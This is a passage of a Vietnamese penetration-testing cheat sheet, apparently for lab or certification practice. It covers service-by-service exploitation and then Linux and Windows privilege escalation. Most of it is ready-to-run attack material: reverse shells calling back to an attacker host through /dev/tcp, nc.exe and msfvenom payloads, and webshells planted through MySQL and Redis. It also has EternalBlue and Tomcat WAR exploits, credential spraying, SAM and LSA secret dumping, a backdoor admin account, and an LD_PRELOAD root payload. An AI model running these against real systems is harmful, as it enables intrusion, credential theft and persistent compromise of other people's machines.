RETR 2              # đọc email số 2
QUIT

# POP3 over SSL (port 995) — cần dùng openssl thay vì telnet
openssl s_client -connect IP:995 -crlf

hydra -L users.txt -P passwords.txt IP pop3  # brute force POP3
```

---

### Port 139 / 445 — SMB
> SMB là file sharing của Windows. Hay bị misconfigured cho **anonymous access**, **write permission**, và hay dính **EternalBlue** (MS17-010).

```bash
# ═══ BƯỚC 1: List shares — không cần credentials ═══
# Chạy: [KALI]
smbclient -L //IP -N
#            ^^  ^^
#            IP  -N = No password (anonymous / guest)
# Output ví dụ:
#   Sharename   Type   Comment
#   ---------   ----   -------
#   ADMIN$      Disk   Remote Admin   ← system share, thường không vào được
#   C$          Disk   Default share  ← system share
#   IPC$        IPC    Remote IPC     ← không có file
#   public      Disk   Public Files   ← TÌM CÁI NÀY → thường truy cập được!
#   Users       Disk                  ← hay có credentials

# ═══ BƯỚC 2: Kiểm tra permission từng share ═══
# Chạy: [KALI]
smbmap -H IP                              # anonymous
smbmap -H IP -u user -p pass             # với credentials
# Output:
#   public     READ ONLY   ← chỉ đọc được
#   data       READ,WRITE  ← WRITE = upload shell nếu map vào webroot!
#   ADMIN$     NO ACCESS

# ═══ BƯỚC 3: Vào share và tải file ═══
# Chạy: [KALI]
smbclient //IP/public -N               # vào share "public" anonymous
smbclient //IP/ShareName -U user       # với user (sẽ hỏi password)

# Các lệnh BÊN TRONG smbclient (giống FTP):
# ls                  → liệt kê file/folder hiện tại
# cd dirname          → vào thư mục con
# get filename        → tải 1 file về Kali
# put filename        → upload file lên share (nếu có WRITE)
# recurse ON          → tự động vào tất cả subfolder
# prompt OFF          → không hỏi confirm từng file
# mget *              → tải TẤT CẢ file (kết hợp với recurse ON để tải cả subfolder)
# mput *.exe          → upload nhiều file
# exit                → thoát

# Ví dụ: tải hết tất cả file trong share về Kali
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
# → đọc offline: config files, .txt, .kdbx, .pdf → tìm credentials

# MOUNT share (tiện hơn cho browsing nhiều file):
# Chạy: [KALI]
mkdir /mnt/smb
mount -t cifs //IP/public /mnt/smb -o username=,password=,vers=2.0
ls /mnt/smb     # browse bình thường như folder local
grep -r "pass" /mnt/smb 2>/dev/null    # tìm password trong tất cả files

# ═══ BƯỚC 4: Enum users/groups nếu cần ═══
# Chạy: [KALI]
netexec smb IP --users --groups --pass-pol   # với credentials
enum4linux -a IP                              # anonymous, full enum
# Lưu ý: pass-pol cho biết lockout threshold → biết spray bao nhiêu lần an toàn

# ═══ BƯỚC 5: Check EternalBlue (MS17-010) ═══
# Chạy: [KALI]
nmap --script smb-vuln-ms17-010 -p 445 IP
# VULNERABLE → dùng Metasploit (nhớ rule 1 lần):
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS IP; set LHOST tun0; run            # → SYSTEM shell!

# ═══ BƯỚC 6: Spray creds sau khi dump ═══
# Chạy: [KALI]
netexec smb 192.168.1.0/24 -u Administrator -p Password123 --continue-on-success
netexec smb 192.168.1.0/24 -u Administrator -H NTLM_HASH --continue-on-success
# [+] 192.168.1.10  SMB  WORKSTATION01  [*] Windows 10  (name:WORKSTATION01)
# [+] 192.168.1.10  SMB  WORKSTATION01  Administrator:Password123 (Pwn3d!)
# [+] 192.168.1.20  SMB  SERVER02       Administrator:Password123 (Pwn3d!)
# → (Pwn3d!) = local admin! → SAM dump, shell

# ═══ TIẾP THEO khi có (Pwn3d!) ═══
# 1. Dump SAM database (local password hashes)
netexec smb IP -u Administrator -p Password123 --sam
# [+] Dumping SAM hashes
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117e245e1b4284d5c73:::
# Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::

# 2. Lấy shell ngay
netexec smb IP -u Administrator -p Password123 -x "whoami"
# [+] WORKSTATION01\Administrator
netexec smb IP -u Administrator -p Password123 --exec-method smbexec -x "whoami /priv"

# 3. Dump LSA secrets (service account creds có thể là domain user)
netexec smb IP -u Administrator -p Password123 --lsa
# [+] CORP\svc_backup:Backup2024!   ← DOMAIN CREDS!
```

---

### Port 389 / 636 — LDAP
> LDAP là "cuốn danh bạ" của Active Directory — chứa thông tin tất cả users, groups, computers. Nếu **anonymous bind** bật → đọc không cần đăng nhập.

**Cú pháp ldapsearch:**
```
ldapsearch -x -H ldap://IP -b "BASE_DN" [filter] [attributes]
```

| Tham số | Ý nghĩa |
|---|---|
| `-x` | Simple authentication (không dùng SASL) |
| `-H ldap://IP` | URL server LDAP. Dùng `ldaps://` cho port 636 (SSL) |
| `-b "dc=corp,dc=local"` | Base DN — bắt đầu search từ đây. Với domain `corp.local` → `dc=corp,dc=local` |
| `-D "user@corp.local"` | Bind DN — dùng user này để authenticate |
| `-w "password"` | Password |
| `(objectClass=user)` | Filter — `*` = tất cả, `(objectClass=user)` = chỉ user accounts |
| `cn sAMAccountName` | Chỉ lấy các attribute này (bỏ trống = lấy tất cả) |

```bash
# ═══ BƯỚC 1: Test anonymous bind ═══
# Chạy: [KALI]
ldapsearch -x -H ldap://IP -b "dc=corp,dc=local"
# Kết quả có data = anonymous bind bật → đọc được không cần creds!
# "No such object" hoặc "Operations error" = cần credentials

# ═══ BƯỚC 2: Lấy danh sách users ═══
# Chạy: [KALI]
ldapsearch -x -H ldap://IP -b "dc=corp,dc=local" \
  -D "user@corp.local" -w "password" \
  "(objectClass=user)" cn sAMAccountName description userPrincipalName

# ═══ BƯỚC 3: TÌM PASSWORD TRONG DESCRIPTION ═══
# Admin lười hay để password tạm trong description: "Temp pass: Summer2023!"
ldapsearch -x -H ldap://IP -b "dc=corp,dc=local" \
  -D "user@corp.local" -w "password" \
  "(description=*)" description sAMAccountName
# → TÌM THẤY PASS → thử ngay: smbclient, evil-winrm, ssh với pass đó

# ═══ BƯỚC 4: Tìm user có thể AS-REP Roast ═══
ldapsearch -x -H ldap://IP -b "dc=corp,dc=local" \
  -D "user@corp.local" -w "password" \
  "(userAccountControl:1.2.840.113556.1.4.803:=4194304)" sAMAccountName
# → user không cần pre-auth → AS-REP roast ngay → impacket-GetNPUsers

# ═══ Windapsearch (dễ dùng hơn) ═══
windapsearch -d corp.local --dc IP -u "" --users              # anonymous
windapsearch -d corp.local --dc IP -u "user" -p "pass" --users --privileged-users
# --privileged-users: tìm user thuộc Admin groups → target ưu tiên
```

---

### Port 1433 — MSSQL
> Microsoft SQL Server. Nếu tìm được credentials → bật `xp_cmdshell` → chạy OS command → reverse shell. Rất nhanh vào được SYSTEM nếu SQL chạy dưới quyền SA.

```bash
# Kết nối SQL Server
impacket-mssqlclient sa:pass@IP              # SQL auth — thử sa/blank, sa/sa trước
impacket-mssqlclient DOMAIN/user:pass@IP -windows-auth  # Windows auth

# Enum databases và tables
SQL> SELECT name FROM sys.databases;
SQL> USE db; SELECT * FROM users;            # dump table users → tìm hash

# Bật xp_cmdshell để chạy OS command từ trong SQL
# Mặc định bị tắt vì nguy hiểm → enable lên
SQL> EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
SQL> EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
SQL> EXEC xp_cmdshell 'whoami';              # test → thường ra: nt service\mssqlserver

# Download nc.exe về target và bắn reverse shell về Kali
SQL> EXEC xp_cmdshell 'certutil -urlcache -split -f http://KALI/nc.exe C:\temp\nc.exe';
SQL> EXEC xp_cmdshell 'C:\temp\nc.exe KALI 4444 -e cmd.exe';

# Linked servers: MSSQL có thể kết nối đến SQL server khác
# → chạy command trên server khác trong mạng nội bộ
SQL> SELECT name FROM sys.servers;
SQL> EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SERVER];
```

---

### Port 2049 — NFS
> NFS là file sharing của Linux/Unix. Lỗi nguy hiểm nhất: **no_root_squash** — root trên Kali = root trên share → đặt SUID bash hoặc inject SSH key → leo root.

```bash
# Xem có share NFS nào có thể mount không
showmount -e IP
# → /home/user (everyone)   ← mount được!

# Xem cấu hình (khi đã vào shell target): tìm no_root_squash
cat /etc/exports
# → /share *(rw,no_root_squash) ← NGUY HIỂM! root Kali = root trên share

# Mount share về Kali
mount -t nfs IP:/share /tmp/nfsmount

# Attack 1: thêm SSH public key của Kali vào home user → SSH không cần password
cp ~/.ssh/id_rsa.pub /tmp/nfsmount/.ssh/authorized_keys
ssh -i ~/.ssh/id_rsa user@IP   # vào ngay!

# Attack 2: đặt SUID bash → target chạy để leo root
# Vì no_root_squash: chmod +s chạy với quyền root của Kali = SUID được set trên server
cp /bin/bash /tmp/nfsmount/bash
chmod +s /tmp/nfsmount/bash
# Trên target: /path/bash -p → shell với euid=root!

umount /tmp/nfsmount   # unmount sau khi xong
```

---

### Port 3306 — MySQL
> MySQL database. Nếu chạy với quyền root và webroot writable → `INTO OUTFILE` ghi webshell thẳng lên web.

```bash
# Thử đăng nhập không có password — misconfiguration phổ biến
mysql -h IP -u root
mysql -h IP -u root -p   # hỏi password

mysql> SHOW DATABASES;
mysql> USE wordpress; SELECT * FROM wp_users;    # hash password WordPress
mysql> SELECT user, password FROM mysql.user;    # hash của MySQL accounts

# Đọc file hệ thống từ trong database (cần quyền FILE)
mysql> SELECT LOAD_FILE('/etc/passwd');
mysql> SELECT LOAD_FILE('/var/www/html/config.php');   # config file → database credentials!

# Ghi webshell vào webroot — nếu MySQL có quyền ghi vào thư mục web
# → tạo ra file PHP trực tiếp trên server mà không cần upload
mysql> SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/sh.php';
# Trigger: http://IP/sh.php?c=id
```

---

### Port 3389 — RDP
> Remote Desktop — giao diện đồ họa Windows. **Pass-the-Hash** với `/pth` cực kỳ hiệu quả — không cần crack hash, dùng thẳng để đăng nhập.

```bash
# Đăng nhập RDP bình thường
xfreerdp /u:Administrator /p:Password123 /v:IP /cert-ignore

# Pass-the-Hash: dùng NTLM hash dump được thay cho password — không cần crack
xfreerdp /u:Administrator /pth:NTLM_HASH /v:IP /cert-ignore /d:.

# Brute force khi không có credentials
hydra -L users.txt -P passwords.txt IP rdp -t 4

# Enable RDP từ command shell khi đang có shell nhưng chưa có RDP
# Tạo user mới → thêm vào admin → bật RDP → mở firewall
net user backdoor P@ssw0rd /add
net localgroup administrators backdoor /add
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
```

---

### Port 5432 — PostgreSQL
> PostgreSQL database. `COPY FROM PROGRAM` là tính năng built-in cho phép chạy OS command — nếu có quyền superuser → RCE ngay.

```bash
# Thử đăng nhập không password với user mặc định
psql -h IP -U postgres

postgres=# \l                    # liệt kê databases
postgres=# \c dbname; \dt        # vào database, xem tables
postgres=# SELECT * FROM users;  # dump data

# COPY FROM PROGRAM: chạy OS command và đọc output vào table — đây là RCE!
postgres=# CREATE TABLE t(o text);
postgres=# COPY t FROM PROGRAM 'id';
postgres=# SELECT * FROM t;      # → uid=0(root)

# Reverse shell qua COPY FROM PROGRAM
postgres=# COPY t FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/KALI/4444 0>&1"';

# Đọc file hệ thống
postgres=# COPY t FROM '/etc/passwd'; SELECT * FROM t;
```

---

### Port 5985 / 5986 — WinRM
> WinRM là PowerShell remoting của Windows. `evil-winrm` cho shell đầy đủ với tính năng **upload/download** file tiện lợi.

```bash
# Kiểm tra credentials có work không trước khi vào
# [+] (Pwn3d!) = đăng nhập được với quyền admin → vào shell ngay
netexec winrm IP -u Administrator -p Password123
netexec winrm IP -u Administrator -H NTLM_HASH    # thử với hash

# Lấy shell
evil-winrm -i IP -u Administrator -p Password123
evil-winrm -i IP -u Administrator -H NTLM_HASH    # Pass-the-Hash

# Các lệnh hay dùng trong shell:
*Evil-WinRM* PS> whoami /priv              # check có SeImpersonatePrivilege không
*Evil-WinRM* PS> upload /path/winpeas.exe  # upload tool từ Kali lên target
*Evil-WinRM* PS> download C:\path\flag.txt # tải file về Kali
```

---

### Port 6379 — Redis
> Redis là in-memory database, thường **không có authentication**. Có thể thay đổi cấu hình và ghi vào file hệ thống → nhiều cách leo root.

```bash
# Ping: PONG = kết nối được, không cần password → misconfigured!
redis-cli -h IP ping

redis-cli -h IP keys '*'      # liệt kê tất cả keys đang lưu trong Redis
redis-cli -h IP get <key>     # đọc giá trị của key

# Attack 1: ghi SSH key vào /root/.ssh/ → SSH vào thẳng root
redis-cli -h IP config set dir /root/.ssh/
redis-cli -h IP config set dbfilename authorized_keys
redis-cli -h IP set pwn "\n\nNỘI_DUNG_PUBLIC_KEY\n\n"
redis-cli -h IP save           # flush ra file thật
ssh -i ~/.ssh/id_rsa root@IP   # SSH vào!

# Attack 2: ghi cron job reverse shell vào crontab của root
redis-cli -h IP config set dir /var/spool/cron/crontabs/
redis-cli -h IP config set dbfilename root
redis-cli -h IP set x "\n\n* * * * * bash -i >& /dev/tcp/KALI/4444 0>&1\n\n"
redis-cli -h IP save           # đợi tối đa 1 phút → cron chạy → shell!

# Attack 3: ghi webshell vào webroot (nếu biết đường dẫn)
redis-cli -h IP config set dir /var/www/html/
redis-cli -h IP config set dbfilename shell.php
redis-cli -h IP set x "<?php system(\$_GET['cmd']); ?>"
redis-cli -h IP save
curl http://IP/shell.php?cmd=id   # trigger
```

---

### Port 8080 / 8443 — Tomcat
> Apache Tomcat chạy ứng dụng Java. **Deploy WAR file** = deploy app độc hại → kích hoạt là có shell. Manager UI có default credentials rất hay không được đổi.

```bash
curl -sI http://IP:8080/   # Server: Apache-Coyote = đây là Tomcat

# Truy cập Manager UI để deploy app — 401 = có Manager, thử credentials mặc định
curl http://IP:8080/manager/html
# Default creds thử theo thứ tự: tomcat:tomcat | admin:admin | tomcat:s3cr3t

# Tạo WAR file chứa reverse shell Java
msfvenom -p java/jsp_shell_reverse_tcp LHOST=KALI LPORT=4444 -f war -o shell.war
nc -lvnp 4444
# Upload WAR qua Manager UI → nhấn Deploy → truy cập http://IP:8080/shell/ → shell!

# Metasploit: tự động làm hết — tìm Manager, upload WAR, trigger
use exploit/multi/http/tomcat_mgr_upload
set HttpUsername tomcat; set HttpPassword tomcat
set RHOSTS IP; set LHOST tun0; run

# Ghostcat (CVE-2020-1938): đọc file nội bộ qua AJP connector port 8009
# /WEB-INF/web.xml thường chứa database credentials
nmap -p 8009 IP
python ajpShooter.py http://IP:8080 8009 /WEB-INF/web.xml read
```

---

### Port 8888 — Jupyter Notebook
> Jupyter Notebook là môi trường Python trên trình duyệt, dùng cho data science. Nếu không có authentication (phổ biến trong môi trường dev/lab) → chạy code Python tùy ý → RCE ngay.

```bash
curl http://IP:8888   # 200 = vào được không cần login!

# Vào UI → New → Python3 Notebook → gõ và chạy code Python:
import subprocess
subprocess.run(['bash', '-c', 'bash -i >& /dev/tcp/KALI/4444 0>&1'])
# Nhấn Shift+Enter để chạy → reverse shell về Kali
```

---

### Port 9200 — Elasticsearch
> Elasticsearch là search engine / NoSQL database. Default **không có authentication** → dump toàn bộ data, thường chứa log, user data, emails.

```bash
curl http://IP:9200/                           # thông tin cluster, version
curl http://IP:9200/_cat/indices?v             # liệt kê tất cả indices (như databases)
curl "http://IP:9200/INDEX/_search?pretty&size=100"  # dump 100 documents từ index
curl "http://IP:9200/_all/_search?q=password&pretty" # tìm document nào có chữ "password"
```

---

### Port 27017 — MongoDB
> MongoDB là NoSQL database. Default config **không có authentication** → đọc/ghi toàn bộ dữ liệu không cần đăng nhập.

```bash
mongosh "mongodb://IP:27017"
> show dbs                                       # liệt kê databases
> use admin; show collections                     # xem tables
> db.users.find()                                 # dump toàn bộ users
> db.users.find({}, {username:1, password:1})     # chỉ lấy username và password
```

---

### Port 161/UDP — SNMP
> SNMP quản lý thiết bị mạng (router, switch, server). **Community string** là "password" — default "public" hay không được đổi → đọc được nhiều thông tin hệ thống.

```bash
sudo nmap -sU -p 161 IP   # scan UDP (cần sudo vì raw socket)

# Brute force community string — mặc định "public" và "private" hay work
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt IP

# Nếu biết community string → dump toàn bộ thông tin
# Trả về: hostname, OS, uptime, interfaces, running processes, installed software
snmpwalk -v2c -c public IP
snmp-check IP -c public    # output được format đẹp hơn, dễ đọc hơn

# OID cụ thể để lấy user accounts trên Windows qua SNMP
snmpwalk -v2c -c public IP 1.3.6.1.4.1.77.1.2.25
```

---

### Port 2375 — Docker API
> Docker API không có authentication = **root trực tiếp trên host**. Mount filesystem host vào container → chroot vào → toàn quyền host.

```bash
curl http://IP:2375/version   # 200 = API exposed, không cần auth!

# Mount toàn bộ / của host vào /mnt trong container Alpine
# chroot /mnt = đổi root thành filesystem của host → đang "ở trong" host như root
docker -H IP:2375 run -it -v /:/mnt alpine chroot /mnt sh
# Từ đây: thêm SSH key, đọc /etc/shadow, lấy flag /root/...
```

---

### Port 873 — rsync
> rsync dùng để sync file. Nếu không có authentication → liệt kê và tải về toàn bộ file → tìm credentials, SSH key, config.

```bash
# Liệt kê module (share) có thể truy cập
rsync rsync://IP/

# Liệt kê nội dung module
rsync rsync://IP/module_name/

# Tải toàn bộ về máy
rsync -av rsync://IP/module_name/ /tmp/rsync_loot/
rsync -av rsync://user@IP/module_name/ /tmp/rsync_loot/   # với auth

# Upload file (nếu có quyền ghi)
rsync shell.php rsync://IP/module_name/shell.php
```

---

### Port 5900 — VNC
> VNC là remote desktop. **Mật khẩu ngắn** (mã hoá yếu, dễ crack) hoặc **không cần authentication**.

```bash
# Brute force VNC password
hydra -P rockyou.txt IP vnc -t 4
medusa -h IP -P rockyou.txt -M vnc

# Kết nối VNC từ Kali
vncviewer IP:5900
# Khi hỏi password, thử: password, 123456, admin, (trống)

# Metasploit: scan và brute force
use auxiliary/scanner/vnc/vnc_login
set RHOSTS IP; set PASS_FILE rockyou.txt; run

# VNC hash dump (nếu tìm được file VNC config trên target)
# File: ~/.vnc/passwd (Linux) hoặc registry (Windows)
# Hash VNC dùng DES với key cố định → decrypt:
cat ~/.vnc/passwd | xxd
# Tool: vncpwd, vncdotool, hoặc Metasploit auxiliary/scanner/vnc/vnc_none_auth
```

---

### Port 623/UDP — IPMI
> IPMI (Intelligent Platform Management Interface) quản lý phần cứng server. **CVE-2013-4786**: dump hash không cần authentication → crack offline → thường ra cleartext password.

```bash
# Scan IPMI
nmap -sU -p 623 IP

# Metasploit: dump IPMI hash không cần creds (CVE-2013-4786)
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS IP; run
# → trả về: username:$RAKPasdf... → crack bằng hashcat

# Crack IPMI hash
hashcat -m 7300 ipmi_hash.txt rockyou.txt
# Mode 7300 = IPMI2 RAKP HMAC-SHA1

# Default credentials thử trước khi crack:
# DELL iDRAC: root/calvin
# HP iLO:     Administrator/(8 ký tự in trên nhãn)
# Supermicro: ADMIN/ADMIN

# Metasploit: brute force IPMI
use auxiliary/scanner/ipmi/ipmi_login
set RHOSTS IP; set USER_FILE users.txt; set PASS_FILE passwords.txt; run
```

---

### Port 1521 — Oracle TNS
> Oracle Database. Brute force SID (tên database) rồi mới login được.

```bash
# Scan Oracle
nmap -sV -p 1521 IP

# Enumerate SID (tên instance)
nmap --script oracle-sid-brute -p 1521 IP
odat sidguesser -s IP

# Brute force credentials
odat passwordguesser -s IP -d SID --accounts-file accounts/accounts_multiple.txt

# Kết nối sau khi có credentials
sqlplus user/pass@IP:1521/SID

# Nếu có quyền DBA → chạy OS command
SQL> exec dbms_scheduler.create_job(job_name=>'j',job_type=>'EXECUTABLE',job_action=>'/bin/bash',additional_info=>'ARGS=ARGUMENT1 "-c" "id > /tmp/out"',enabled=>TRUE);
```

---

## 🗂️ TỔNG HỢP PORT NHANH

| Port | Service | Tool đầu tiên | Dấu hiệu nguy hiểm |
|------|---------|---------------|-------------------|
| 21 | FTP | `ftp IP` → anonymous | Write to webroot |
| 22 | SSH | `ssh -i key user@IP` | Reuse creds, old version |
| 25 | SMTP | `nc IP 25` + VRFY | Open relay, user enum |
| 53 | DNS | `dig axfr @IP domain` | Zone transfer thành công |
| 80/443 | HTTP | `gobuster` + `whatweb` | Upload, LFI, SQLi, SSTI, XXE |
| 110 | POP3 | `telnet IP 110` | Email có creds |
| 139/445 | SMB | `smbclient -L //IP -N` | Write share, no-auth, MS17-010 |
| 389 | LDAP | `ldapsearch -x` | Anonymous bind, description có pass |
| 873 | rsync | `rsync rsync://IP/` | No-auth = dump files |
| 1433 | MSSQL | `impacket-mssqlclient` | xp_cmdshell, sa blank pass |
| 1521 | Oracle | `odat sidguesser -s IP` | DBA role = OS command |
| 2049 | NFS | `showmount -e IP` | no_root_squash |
| 2375 | Docker API | `curl http://IP:2375` | Exposed = host root |
| 3306 | MySQL | `mysql -h IP -u root` | No pass, INTO OUTFILE webroot |
| 3389 | RDP | `xfreerdp /pth:HASH` | Pass-the-Hash |
| 5432 | PostgreSQL | `psql -h IP -U postgres` | COPY FROM PROGRAM = RCE |
| 5900 | VNC | `vncviewer IP` | Default/weak password |
| 5985 | WinRM | `evil-winrm -i IP` | Admin hash = full shell |
| 6379 | Redis | `redis-cli -h IP ping` | No-auth + chạy root |
| 8080 | Tomcat | Manager `/manager/html` | Default creds → WAR deploy |
| 8888 | Jupyter | `curl http://IP:8888` | No-auth = RCE |
| 9200 | Elasticsearch | `curl http://IP:9200` | No-auth = dump all |
| 27017 | MongoDB | `mongosh IP` | No-auth = dump all |
| 161/udp | SNMP | `onesixtyone IP` | Community=public |
| 623/udp | IPMI | Metasploit dumphashes | Hash dump no-auth = crack pass |

---

## 🐧 LINUX PRIVILEGE ESCALATION

> Mục tiêu: từ user thường leo lên `root`. Chạy hết checklist này ngay sau khi lấy được shell.

```bash
# Chạy: [TARGET]
id; whoami; uname -a; hostname
# uid=1001(john) gid=1001(john) groups=1001(john),4(adm),27(sudo)
# Linux target01 5.4.0-91-generic #102-Ubuntu SMP Thu Nov 11 14:46:36 UTC 2021 x86_64
# → kernel 5.4.0-91 → tra CVE DirtyPipe / exploit-db

# ═══ 1. SUDO — leo root ngay nếu có NOPASSWD ═══
sudo -l
# User john may run the following commands on target01:
#     (ALL) NOPASSWD: /usr/bin/python3   ← NOPASSWD python → root ngay!
#     (root) /opt/backup.sh              ← script writable? check!
#     (ALL : ALL) ALL                    ← full sudo → sudo bash

# ═══ 2. SUID — tìm binary đặc biệt ═══
find / -perm -u=s -type f 2>/dev/null | grep -v snap
# /usr/bin/find          ← GTFOBins: find . -exec /bin/bash -p \;
# /usr/bin/python3.8     ← python -c 'import os; os.setuid(0); os.system("/bin/bash")'
# /usr/bin/pkexec        ← CVE-2021-4034 PwnKit!
# /home/dev/app          ← custom binary → strings/ltrace → tìm bị khai thác thế nào

# ═══ 3. Capabilities ═══
getcap -r / 2>/dev/null
# /usr/bin/python3.8 = cap_setuid+ep   ← python setuid(0) → root!
# /usr/bin/perl      = cap_setuid+ep   ← perl -e 'use POSIX; setuid(0); exec "/bin/bash";'

# ═══ 4. Cron ═══
cat /etc/crontab; ls /etc/cron.d/ /etc/cron.hourly/ /var/spool/cron/
# * * * * * root /opt/cleanup.sh       ← cron root mỗi phút!
ls -la /opt/cleanup.sh
# -rwxrwxrwx root root   ← TẤT CẢ ĐỀU GHI ĐƯỢC → thêm reverse shell!

# ═══ 5. Writable paths & local services ═══
find / -writable -type f 2>/dev/null | grep -v "proc\|sys\|dev\|run"
ss -tlnp     # service ẩn trên localhost (127.0.0.1:PORT không thấy từ ngoài)
# LISTEN  0   128   127.0.0.1:8080  ← web nội bộ! → ssh -L 8080:127.0.0.1:8080 ... → xem

# ═══ 6. Credentials lộ ═══
env | grep -i "pass\|key\|token\|secret"
cat ~/.bash_history | grep -i "pass\|ssh\|curl"
grep -r "password" /var/www /home /etc 2>/dev/null | grep -v "Binary\|#" | head -20

# Auto enum:
./linpeas.sh | tee /tmp/lp.txt
# Đọc: highlight ĐỎ = khai thác được ngay | vàng = khả nghi
```

**Exploitation:**
```bash
# Sudo python: python có thể gọi os.system → spawn bash với UID 0
sudo python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# SUID find: find có -exec → chạy bash với quyền owner (root)
find . -exec /bin/bash -p \;
# -p = privileged mode, giữ euid=root thay vì reset về user thường

# Cron script writable: thêm reverse shell vào script mà cron của root đang chạy
echo 'bash -i >& /dev/tcp/KALI/4444 0>&1' >> /opt/cleanup.sh
# Đợi tối đa 1 phút → cron trigger → shell với quyền root

# NFS no_root_squash: đặt SUID bash từ Kali → target dùng để leo
cp /bin/bash /tmp/nfsmount/bash && chmod +s /tmp/nfsmount/bash
# Trên target: /path/bash -p → euid=root!

# Writable /etc/passwd: thêm user mới có UID 0 (root)
openssl passwd -1 -salt x pass123   # tạo hash
echo 'hacked:$1$x$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacked   # su bằng password vừa tạo → shell root

# PATH Hijack: script root chạy lệnh "curl" không đủ đường dẫn tuyệt đối
# → ta tạo file curl giả trong /tmp → đặt /tmp lên đầu PATH → root chạy curl = chạy bash
echo '/bin/bash' > /tmp/curl && chmod +x /tmp/curl
export PATH=/tmp:$PATH

# LD_PRELOAD qua sudo (env_keep+=LD_PRELOAD trong sudo -l):
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0); setuid(0);
    system("/bin/bash -p");
}
EOF
gcc -fPIC -shared -nostartfiles -o /tmp/evil.so /tmp/evil.c
sudo LD_PRELOAD=/tmp/evil.so PROGRAM_CÓ_SUDO   # thay bằng program được phép sudo

# Docker group: user trong nhóm docker = root thực tế
id | grep docker
docker run -it -v /:/mnt --rm alpine chroot /mnt bash

# LXD/LXC group:
id | grep lxd
# Trên Kali: build alpine image
git clone https://github.com/saghul/lxd-alpine-builder
cd lxd-alpine-builder; ./build-alpine
# [TARGET] Import và mount host
lxc image import alpine-*.tar.gz --alias myimage
lxc init myimage privesc -c security.privileged=true
lxc config device add privesc mydevice disk source=/ path=/mnt/root recursive=true
lxc start privesc && lxc exec privesc /bin/sh
chroot /mnt/root   # root shell của host

# Wildcard injection trong cron:
# Cron root: tar cf /backup/archive.tar * (trong thư mục writable)
echo 'bash -i >& /dev/tcp/KALI/4444 0>&1' > /path/shell.sh
chmod +x /path/shell.sh
touch '/path/--checkpoint=1'
touch '/path/--checkpoint-action=exec=bash shell.sh'

# Kernel exploit
uname -r   # check version
searchsploit linux kernel 5.15
# DirtyPipe (CVE-2022-0847): Linux kernel 5.8–5.16.11
# → patch SUID binary → shell root
```

---

## 🪟 WINDOWS PRIVILEGE ESCALATION

> Chạy ngay sau khi lấy shell Windows. Ưu tiên check `whoami /priv` trước.

```powershell
# Chạy: [TARGET] (PowerShell hoặc cmd)

# ═══ BƯỚC 1: Xem ai mình là — đọc kết quả rất kỹ! ═══
whoami /priv
# PRIVILEGES INFORMATION
# ----------------------
# Privilege Name                Description                               State
# ============================= ========================================= ========
# SeImpersonatePrivilege        Impersonate a client after authentication Enabled  ← POTATO!
# SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
# SeBackupPrivilege             Back up files and directories             Disabled ← SAM dump!
# SeDebugPrivilege              Debug programs                            Disabled ← Mimikatz!

whoami /groups
# GROUP INFORMATION
# BUILTIN\IIS_IUSRS                     ← web service account → SeImpersonate
# NT SERVICE\MSSQLSERVER                ← MSSQL service → xp_cmdshell
# BUILTIN\Administrators                ← ADMIN! → dump SAM ngay

# ═══ BƯỚC 2: Auto enum — đọc kết quả highlight ĐỎ trước ═══
.\winpeas.exe              # màu đỏ = khai thác được ngay | tải: github.com/peass-ng
.\PowerUp.ps1; Invoke-AllChecks
# [*] Checking for unquoted service paths...  → Unquoted path found!
# [*] Checking AlwaysInstallElevated...       → Enabled!
# [*] Checking for modifiable services...     → Writable binary!

# ═══ BƯỚC 3: Check services ═══
Get-CimInstance win32_service | select Name,State,PathName,StartName | ft -auto
# vulnerable_svc  Running  C:\Program Files\My App\service.exe  LocalSystem ← Unquoted!
# weak_svc        Running  C:\vuln\svc.exe                      LocalSystem ← Writable binary?
icacls "C:\vuln\svc.exe"      # ai có quyền ghi? Everyone:(F) = leo root!
```

**SeImpersonatePrivilege — Potato Attacks:**
```powershell
# IIS, MSSQL, Tomcat service account thường có privilege này.
# Nguyên lý: impersonate token của SYSTEM bằng trick named pipe.

# Windows Server 2019/2022, Windows 10/11:
.\GodPotato-NET4.exe -cmd "whoami"
.\GodPotato-NET4.exe -cmd "nc.exe KALI 4444 -e cmd"

# Windows Server 2016/2019:
.\PrintSpoofer64.exe -i -c cmd

# JuicyPotato: KHÔNG dùng được trên Server 2019+ (đã bị patch)
```

**Unquoted Service Path:**
```powershell
# Windows tìm executable theo từng phần của path nếu không có ngoặc kép.
# Ví dụ: C:\Program Files\My App\service.exe
# Windows thử: C:\Program.exe → C:\Program Files\My.exe → ...
# → đặt payload vào C:\Program Files\My.exe → service restart = RCE với quyền SYSTEM!
Get-WmiObject Win32_Service | Where {
  $_.PathName -notmatch '"' -and $_.PathName -match ' '
} | select Name,PathName

msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f exe -o "C:\Program Files\My App\My.exe"
sc stop "ServiceName" && sc start "ServiceName"
```

**AlwaysInstallElevated:**
```powershell
# Nếu cả 2 registry key này = 1: file MSI luôn install với quyền SYSTEM dù user thường cài
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f msi -o shell.msi
